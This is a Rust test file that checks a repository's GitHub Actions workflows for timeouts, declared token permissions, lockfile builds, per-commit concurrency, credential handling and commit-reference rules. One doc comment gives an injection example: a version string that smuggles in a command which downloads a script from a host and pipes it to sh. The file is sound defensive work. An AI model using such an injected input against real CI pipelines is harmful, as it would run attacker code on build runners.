//! What every workflow must say about itself, checked without a runner (M13).
//!
//! The workflows are the one part of this repository that is not exercised by running it
//! locally: their first execution is on GitHub, and for months at a time GitHub ran none
//! of them. So the properties that matter — a job cannot hang for six hours, a script
//! cannot be handed shell through an input, a push to `main` cannot lose its verdict to
//! the next one, a token is not left where a step could use it — are read off the files
//! here, where a change that breaks one fails `cargo test` on the machine that made it.
//!
//! Line-based on purpose, like `ci-local.sh`: the workflows use a small, regular subset of
//! YAML, and a parser that accepted more would be a dependency taken to check a convention.

#![allow(clippy::expect_used, clippy::unwrap_used, clippy::panic)]

use std::path::PathBuf;

use tn_conformance::{bash, posix_path, root};

/// Every workflow, with its text.
fn workflows() -> Vec<(String, String)> {
    let dir = root().join(".github/workflows");
    let mut out: Vec<(String, String)> = std::fs::read_dir(&dir)
        .expect("workflows")
        .filter_map(Result::ok)
        .map(|entry| entry.path())
        .filter(|path| path.extension().is_some_and(|e| e == "yml" || e == "yaml"))
        .map(|path| {
            let name = path.file_name().unwrap().to_string_lossy().into_owned();
            (name, std::fs::read_to_string(&path).expect("readable"))
        })
        .collect();
    out.sort();
    assert!(out.len() >= 8, "only {} workflows found", out.len());
    out
}

/// Each job under `jobs:` as `(id, its lines)`.
fn jobs(text: &str) -> Vec<(String, Vec<&str>)> {
    let lines: Vec<&str> = text.lines().collect();
    let Some(start) = lines.iter().position(|l| *l == "jobs:") else {
        return Vec::new();
    };
    let is_job = |line: &str| {
        line.starts_with("  ")
            && !line.starts_with("   ")
            && line.trim_end().ends_with(':')
            && !line.trim_start().starts_with('#')
    };
    let headers: Vec<usize> = (start + 1..lines.len())
        .filter(|&i| lines.get(i).is_some_and(|l| is_job(l)))
        .collect();
    headers
        .iter()
        .enumerate()
        .map(|(k, &h)| {
            let end = headers.get(k + 1).copied().unwrap_or(lines.len());
            let id = lines
                .get(h)
                .unwrap()
                .trim()
                .trim_end_matches(':')
                .to_owned();
            (id, lines.get(h..end).unwrap().to_vec())
        })
        .collect()
}

/// The text of every `run:` step, one-line and block alike.
fn scripts(text: &str) -> Vec<String> {
    let lines: Vec<&str> = text.lines().collect();
    let mut out = Vec::new();
    let mut i = 0;
    while let Some(line) = lines.get(i) {
        let trimmed = line.trim_start().trim_start_matches("- ");
        if let Some(rest) = trimmed.strip_prefix("run:") {
            let indent = line.len() - line.trim_start().len();
            if rest.trim() == "|" {
                let mut block = String::new();
                i += 1;
                while let Some(next) = lines.get(i) {
                    let next_indent = next.len() - next.trim_start().len();
                    if !next.trim().is_empty() && next_indent <= indent {
                        break;
                    }
                    block.push_str(next);
                    block.push('\n');
                    i += 1;
                }
                out.push(block);
                continue;
            }
            out.push(rest.trim().to_owned());
        }
        i += 1;
    }
    out
}

/// Every job has a timeout (CI-19).
///
/// GitHub's default is six hours. One hung macOS test leg at that length cost about twice
/// the monthly Actions allowance; with a timeout it costs what the job normally takes.
#[test]
fn every_job_has_a_timeout() {
    let mut missing = Vec::new();
    for (file, text) in workflows() {
        for (id, lines) in jobs(&text) {
            let calls_a_workflow = lines.iter().any(|l| l.starts_with("    uses:"));
            let has_timeout = lines.iter().any(|l| l.starts_with("    timeout-minutes:"));
            if !calls_a_workflow && !has_timeout {
                missing.push(format!("{file} / {id}"));
            }
        }
    }
    assert!(
        missing.is_empty(),
        "jobs with no timeout:\n{}",
        missing.join("\n")
    );
}

/// Every workflow says what its token may do (SEC-16).
#[test]
fn every_workflow_declares_its_permissions() {
    let missing: Vec<String> = workflows()
        .into_iter()
        .filter(|(_, text)| !text.lines().any(|l| l.starts_with("permissions:")))
        .map(|(file, _)| file)
        .collect();
    assert!(
        missing.is_empty(),
        "workflows inheriting the repository's default token permissions: {missing:?}"
    );
}

/// No input reaches a script except through the environment (CI-23, SEC-16).
///
/// `${{ inputs.version }}` inside `run:` is substituted before the shell sees it, so a
/// version of `1.0'; curl evil | sh; '` is shell. In `env:` it is a value.
#[test]
fn no_input_is_spliced_into_a_script() {
    let mut spliced = Vec::new();
    for (file, text) in workflows() {
        for script in scripts(&text) {
            for marker in ["${{ inputs.", "${{ github.event.inputs."] {
                if script.contains(marker) {
                    spliced.push(format!("{file}: {}", script.lines().next().unwrap_or("")));
                }
            }
        }
    }
    assert!(spliced.is_empty(), "{}", spliced.join("\n"));
}

/// A push to `main` cannot lose its verdict to the next push (CI-15).
///
/// A concurrency group holds one running and one pending run, and a newer pending run
/// cancels the older one whatever `cancel-in-progress` says — which is how four commits on
/// 2026-09-03 got no verdict. A group per commit has nothing to queue behind.
#[test]
fn a_push_to_main_gets_a_concurrency_group_of_its_own() {
    let ci = std::fs::read_to_string(root().join(".github/workflows/ci.yml")).expect("ci.yml");
    let group = ci
        .lines()
        .skip_while(|l| *l != "concurrency:")
        .find(|l| l.trim_start().starts_with("group:"))
        .expect("ci.yml has a concurrency group");
    assert!(
        group.contains("github.sha"),
        "ci.yml's concurrency group does not separate commits: {group}"
    );
}

/// Every cargo command CI runs uses the committed lockfile (CI-28).
#[test]
fn ci_builds_from_the_lockfile() {
    let ci = std::fs::read_to_string(root().join(".github/workflows/ci.yml")).expect("ci.yml");
    let unlocked: Vec<String> = scripts(&ci)
        .into_iter()
        .filter(|s| s.contains("cargo ") && !s.contains("cargo fmt") && !s.contains("--locked"))
        .collect();
    assert!(
        unlocked.len() < scripts(&ci).len(),
        "no scripts parsed out of ci.yml"
    );
    assert!(unlocked.is_empty(), "{unlocked:#?}");
}

/// A checkout keeps the job's token only where the job pushes (CI-28).
#[test]
fn no_checkout_keeps_a_token_it_does_not_need() {
    let mut kept = Vec::new();
    for (file, text) in workflows() {
        if scripts(&text).iter().any(|s| s.contains("git push")) {
            continue;
        }
        let lines: Vec<&str> = text.lines().collect();
        for (i, line) in lines.iter().enumerate() {
            if !line
                .trim_start()
                .trim_start_matches("- ")
                .starts_with("uses: actions/checkout@")
            {
                continue;
            }
            let indent = line.len() - line.trim_start().len();
            let declared = lines
                .iter()
                .skip(i + 1)
                .take_while(|l| l.trim().is_empty() || l.len() - l.trim_start().len() > indent)
                .any(|l| l.trim() == "persist-credentials: false");
            if !declared {
                kept.push(format!("{file}:{}", i + 1));
            }
        }
    }
    assert!(
        kept.is_empty(),
        "checkouts that leave a token in .git/config in a workflow that never pushes:\n{}",
        kept.join("\n")
    );
}

/// The docs check runs on every pull request (DOC-28).
///
/// It had a path filter listing documents, and so skipped the pull requests that change
/// what documents are derived from — a crate, a script, a workflow, an example.
#[test]
fn the_docs_check_runs_on_every_pull_request() {
    let text = std::fs::read_to_string(root().join(".github/workflows/docs-check.yml"))
        .expect("docs-check.yml");
    let after: Vec<&str> = text
        .lines()
        .skip_while(|l| l.trim() != "pull_request:")
        .skip(1)
        .take_while(|l| {
            l.starts_with("    ") || l.trim().is_empty() || l.trim_start().starts_with('#')
        })
        .collect();
    assert!(
        !after.iter().any(|l| l.trim_start().starts_with("paths")),
        "docs-check.yml filters pull requests by path again"
    );
}

/// Issues start from a template, and the drift template files where the bot files (ISS-19).
#[test]
fn issue_templates_are_required_and_drift_reports_share_the_bots_labels() {
    let dir = root().join(".github/ISSUE_TEMPLATE");
    let config = std::fs::read_to_string(dir.join("config.yml")).expect("config.yml");
    assert!(config.contains("blank_issues_enabled: false"), "{config}");
    assert!(config.contains("security/advisories/new"), "{config}");
    let template = std::fs::read_to_string(dir.join("portal_drift.md")).expect("template");
    let bot = std::fs::read_to_string(root().join(".github/workflows/portal-drift.yml"))
        .expect("portal-drift.yml");
    assert!(
        bot.contains("'portal-drift'"),
        "the bot no longer labels portal-drift"
    );
    let labels = template
        .lines()
        .find(|l| l.starts_with("labels:"))
        .expect("the template sets labels");
    assert!(
        labels.contains("\"portal-drift\""),
        "a drift reported by hand is not found under the label the bot files under: {labels}"
    );
}

// ------------------------------------------------------------- commit references

/// A scratch repository with one commit per message, returned with the base commit.
fn repository(messages: &[&str]) -> (PathBuf, String) {
    let dir = std::env::temp_dir().join(format!(
        "tn-commit-refs-{}-{}",
        std::process::id(),
        messages.len() + messages.iter().map(|m| m.len()).sum::<usize>()
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("dir");
    let git = |args: &[&str]| {
        let status = std::process::Command::new("git")
            .args(args)
            .current_dir(&dir)
            .env("GIT_AUTHOR_NAME", "t")
            .env("GIT_AUTHOR_EMAIL", "t@example.invalid")
            .env("GIT_COMMITTER_NAME", "t")
            .env("GIT_COMMITTER_EMAIL", "t@example.invalid")
            .output()
            .expect("git runs");
        assert!(status.status.success(), "git {args:?}: {status:?}");
        String::from_utf8_lossy(&status.stdout).trim().to_owned()
    };
    git(&["init", "-q"]);
    git(&["commit", "-q", "--allow-empty", "-m", "base Refs #1"]);
    let base = git(&["rev-parse", "HEAD"]);
    for message in messages {
        git(&["commit", "-q", "--allow-empty", "-m", message]);
    }
    (dir, base)
}

fn check(dir: &PathBuf, base: &str) -> (bool, String) {
    let script = posix_path(&root().join("scripts/check-commit-refs.sh"));
    let output = bash()
        .arg(script)
        .arg(base)
        .arg("HEAD")
        .current_dir(dir)
        .output()
        .expect("bash runs");
    (
        output.status.success(),
        format!(
            "{}{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        ),
    )
}

/// A commit that names no issue fails the check, by its subject (ISS-20).
#[test]
fn a_commit_without_an_issue_reference_fails_the_check() {
    let (dir, base) = repository(&["Fix the parser\n\nRefs #75", "Tidy up a comment"]);
    let (passed, output) = check(&dir, &base);
    assert!(!passed, "a commit naming no issue passed:\n{output}");
    assert!(output.contains("Tidy up a comment"), "{output}");
    assert!(!output.contains("Fix the parser —"), "{output}");
    let _ = std::fs::remove_dir_all(&dir);
}

/// References and reasoned exemptions pass; a bare marker does not.
#[test]
fn references_and_reasoned_exemptions_pass() {
    let (dir, base) = repository(&[
        "Fix the parser\n\nFixes #75",
        "Bump a dependency [no-issue] routine lockfile refresh",
    ]);
    let (passed, output) = check(&dir, &base);
    assert!(passed, "{output}");
    let _ = std::fs::remove_dir_all(&dir);

    let (dir, base) = repository(&["Something [no-issue]"]);
    let (passed, output) = check(&dir, &base);
    assert!(!passed, "`[no-issue]` with no reason passed:\n{output}");
    let _ = std::fs::remove_dir_all(&dir);
}

/// CI-29: the characterisation workflow proposes its measurement on a branch of its own,
/// with a pull request and a CI run, rather than pushing to the branch it ran on — which
/// was `main`, where a push made with the job's token starts no workflow, so the commit
/// was never tested.
#[test]
fn a_measurement_is_proposed_rather_than_pushed_to_main() {
    let text = std::fs::read_to_string(
        tn_conformance::root().join(".github/workflows/portal-characterisation.yml"),
    )
    .expect("portal-characterisation.yml");
    let script = scripts(&text).join("\n");
    assert!(
        !script.contains("HEAD:${GITHUB_REF_NAME}") && !script.contains("HEAD:main"),
        "portal-characterisation.yml pushes to the branch it ran on"
    );
    for step in [
        "git push origin \"$BRANCH\"",
        "gh pr create",
        "gh workflow run ci.yml --ref \"$BRANCH\"",
        "[no-issue]",
    ] {
        assert!(
            script.contains(step),
            "portal-characterisation.yml lost `{step}`"
        );
    }
}

/// Every owner `CODEOWNERS` names can exist on this repository (CI-24).
///
/// The repository belongs to a personal account, so an owner is a user handle; a team
/// handle (`@org/team`) needs an organisation, and `@maintainers` matched neither. GitHub
/// reported "Unknown owner on line 1" and routed no review, and a required code-owner
/// review would have been unsatisfiable.
#[test]
fn codeowners_names_only_owners_that_exist() {
    let text = std::fs::read_to_string(tn_conformance::root().join("CODEOWNERS"))
        .expect("CODEOWNERS at the repository root");
    let mut rules = 0;
    for line in text.lines().map(str::trim) {
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        rules += 1;
        let owners: Vec<&str> = line.split_whitespace().skip(1).collect();
        assert!(
            !owners.is_empty(),
            "a CODEOWNERS rule with no owner: `{line}`"
        );
        for owner in owners {
            assert_eq!(
                owner, "@aymenbelarbi",
                "CODEOWNERS names `{owner}`; on a personal-account repository the only \
                 owner who exists with write access is its owner"
            );
        }
    }
    assert!(rules > 0, "CODEOWNERS has no rule");
}
